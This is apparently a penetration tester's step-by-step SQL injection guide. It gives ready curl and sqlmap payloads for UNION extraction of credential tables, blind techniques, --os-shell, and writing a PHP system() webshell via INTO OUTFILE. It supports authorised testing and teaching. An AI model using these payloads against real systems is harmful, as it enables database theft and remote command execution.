> **Purpose:** SQL injection is the web bug with the highest ceiling: one quote in a parameter can become database read, file read, file write, or authentication bypass. Work in one direction — confirm the injection, learn the query shape, extract data in-band, and only fall back to blind techniques when the page stops showing output. Automate last, not first, so you can explain every result.

## Detect SQL injection

### Step 01 — Probe the parameter

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/<PATH>?id=1'"
curl -sS "http://<TARGET_IP>/<PATH>?id=1%27"
curl -sS "http://<TARGET_IP>/<PATH>?id=1 AND 1=1"
curl -sS "http://<TARGET_IP>/<PATH>?id=1 AND 1=2"
curl -sS "http://<TARGET_IP>/<PATH>?id=1' AND '1'='1"
curl -sS "http://<TARGET_IP>/<PATH>?id=1' AND '1'='2"
```

```text
'
'
1 AND 1=1
1 AND 1=2
1' AND '1'='1
1' AND '1'='2
```

**Look for:** a database error on the bare quote, or a page that renders normally for `1=1` and breaks for `1=2`.
**Decision:** a pair of true/false responses differs → the parameter is injectable; go to Step 02. Only a generic error → keep the error text, it often names the DBMS. Nothing changes → test headers, cookies, and JSON bodies before giving up.
**Next:** Step 02.
**Common mistake:** stopping after one quote. Numeric, string, and parenthesis contexts all behave differently; try `1)`, `1'`, `1"`, and `1')`.
**Evidence:** the exact request, the true response, and the false response.

### Step 02 — Find the column count

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/<PATH>?id=1' ORDER BY 1-- -"
curl -sS "http://<TARGET_IP>/<PATH>?id=1' ORDER BY 5-- -"
curl -sS "http://<TARGET_IP>/<PATH>?id=1' UNION SELECT NULL-- -"
curl -sS "http://<TARGET_IP>/<PATH>?id=1' UNION SELECT NULL,NULL,NULL,NULL-- -"
```

**Look for:** `ORDER BY` succeeds up to N and errors at N+1, or `UNION SELECT` only succeeds when the column count matches.
**Decision:** column count known → Step 03. `ORDER BY` is filtered → use `UNION SELECT NULL` counting; it works even when errors are hidden.
**Next:** Step 03.
**Common mistake:** using `--` without a trailing space or `+` in a URL. MySQL needs `-- -`, `#`, or `/* */`; MSSQL needs `--`.
**Evidence:** the successful column count and the comment syntax that worked.

## Enumerate

### Step 03 — Extract data in-band

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/<PATH>?id=-1' UNION SELECT 1,2,3,4-- -"
curl -sS "http://<TARGET_IP>/<PATH>?id=-1' UNION SELECT 1,@@version,user(),database()-- -"
curl -sS "http://<TARGET_IP>/<PATH>?id=-1' UNION SELECT 1,table_name,3,4 FROM information_schema.tables-- -"
curl -sS "http://<TARGET_IP>/<PATH>?id=-1' UNION SELECT 1,column_name,3,4 FROM information_schema.columns WHERE table_name='users'-- -"
curl -sS "http://<TARGET_IP>/<PATH>?id=-1' UNION SELECT 1,username,password,4 FROM users-- -"
```

**Look for:** numbers or strings reflected in the page, then the database version, the current user, and rows from `information_schema`.
**Decision:** reflected columns return data → keep extracting and go to Step 07 if you need files. No reflection but the query runs → Step 04 or Step 05.
**Next:** Step 04, Step 05, or Step 07.
**Common mistake:** putting the payload in a column that is not rendered. Map which of `1,2,3,4` appears before adding real queries.
**Evidence:** the version string, the table list, and the credential rows (redacted).

## Exploit

### Step 04 — Boolean-based blind

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/<PATH>?id=1' AND SUBSTRING(database(),1,1)='a'-- -"
curl -sS "http://<TARGET_IP>/<PATH>?id=1' AND ASCII(SUBSTRING(database(),1,1))>77-- -"
curl -sS "http://<TARGET_IP>/<PATH>?id=1' AND (SELECT COUNT(*) FROM users)>0-- -"
```

**Look for:** two stable page states — one for true, one for false — that you can tell apart by length, text, or status.
**Decision:** the two states are reliable → automate the comparison in Step 06. The page always looks the same → Step 05.
**Next:** Step 05 or Step 06.
**Common mistake:** comparing the whole page when only one element changes. Baseline the response size and diff it (`wc -c`), or grep for a marker string.
**Evidence:** the true/false pair and the recovered characters with the request that produced each.

### Step 05 — Time-based blind

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -w '%{time_total}\n' -o /dev/null "http://<TARGET_IP>/<PATH>?id=1' AND SLEEP(5)-- -"
curl -sS -w '%{time_total}\n' -o /dev/null "http://<TARGET_IP>/<PATH>?id=1'; WAITFOR DELAY '0:0:5'-- -"
curl -sS -w '%{time_total}\n' -o /dev/null "http://<TARGET_IP>/<PATH>?id=1' AND pg_sleep(5)-- -"
```

**Look for:** roughly five seconds of extra latency for the injected request and no delay for the control.
**Decision:** the delay is repeatable → use `sqlmap` in Step 06 with `--technique=T`. Delay appears on every request → the network or a WAF is the cause, not the query.
**Next:** Step 06.
**Common mistake:** trusting a single slow response. Run the control and the payload three times each; time-based results are noisy.
**Evidence:** the timings for payload and control, with the DBMS-specific delay function.

### Step 06 — Automate with sqlmap

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sqlmap -u "http://<TARGET_IP>/<PATH>?id=1" --batch --dbs
sqlmap -u "http://<TARGET_IP>/<PATH>?id=1" --batch -D <DATABASE> --tables
sqlmap -u "http://<TARGET_IP>/<PATH>?id=1" --batch -D <DATABASE> -T users --dump
sqlmap -r request.txt --batch --level 3 --risk 2 --technique=BEUST
sqlmap -u "http://<TARGET_IP>/<PATH>?id=1" --batch --os-shell
```

**Look for:** the injection type, the back-end DBMS, and the dumped rows.
**Decision:** sqlmap confirms a technique you already proved → good. sqlmap finds something you did not → go back to Step 01 and understand it manually before reporting it.
**Next:** Step 07 or credential reuse.
**Common mistake:** letting `--os-shell` write to the target as a first test. It is state-changing; get authorisation and prefer `--file-read`.
**Evidence:** the sqlmap log, the DBMS, and the dumped table.

### Step 07 — Read and write files

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the database user has `FILE` (MySQL) or the equivalent bulk/file privilege, and you know the target OS. Writing files changes the target; confirm scope first.

```bash
sqlmap -u "http://<TARGET_IP>/<PATH>?id=1" --batch --file-read="/etc/passwd"
sqlmap -u "http://<TARGET_IP>/<PATH>?id=1" --batch --file-write=./shell.php --file-dest="/var/www/html/shell.php"
curl -sS "http://<TARGET_IP>/shell.php?cmd=id"
```

```text
' UNION SELECT LOAD_FILE('/etc/passwd'),2,3,4-- -
' UNION SELECT '<?php system($_GET["cmd"]); ?>',2,3,4 INTO OUTFILE '/var/www/html/shell.php'-- -
```

**Look for:** file contents in the response, or a written file that the web server executes.
**Decision:** read works → harvest configs and keys. Write works → upload a harmless canary, then a webshell only on an authorised target, and remove it afterwards.
**Next:** local enumeration from the webshell.
**Common mistake:** guessing the webroot. Read the web server config or an error page first; `INTO OUTFILE` fails silently on a wrong path.
**Evidence:** the file path, the read-back, and the webshell command output.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Quote causes an error | Map the context (Step 01) | Assume MySQL |
| True/false responses differ | UNION or boolean (Steps 02–04) | Jump straight to sqlmap |
| Page shows no output | Time-based (Step 05) | Declare it unexploitable |
| Column count known | UNION extract (Step 03) | Guess column names |
| `FILE` privilege | Read files (Step 07) | Write to a live site unapproved |
| Credentials dumped | Reuse them (Passwords page) | Stop at the dump |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `You have an error in your SQL syntax` | Quote broke the query | Good sign; adjust the comment syntax |
| Every request returns the same page | Errors hidden, output not reflected | Try boolean then time-based |
| `UNION` column mismatch | Wrong column count | Recount with `ORDER BY` |
| `--` ignored | Missing space after the comment | Use `-- -`, `#`, or `/* */` |
| sqlmap says "not injectable" | WAF, CSRF token, or wrong parameter | Save the request (`-r`), add cookies and headers |
| Delay in every response | Network jitter or WAF throttling | Re-baseline and repeat the control |

## Evidence

- The vulnerable URL, parameter, and the exact payload.
- The injection type and back-end DBMS.
- The true/false or timing proof that confirmed it.
- Every table and row you extracted (redact secrets in the report).
- For file access: the path, the contents, and the cleanup.

## References

- `sqlmap -hh`, `man curl`.
- PortSwigger SQL injection: <https://portswigger.net/web-security/sql-injection>
- OWASP WSTG, injection testing: <https://owasp.org/www-project-web-security-testing-guide/>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `sqlmap` and `curl`. No target was contacted, so every step is **Documented**. Injection syntax is DBMS dependent; Step 07 is **Advanced**, can change the target, and needs authorisation.
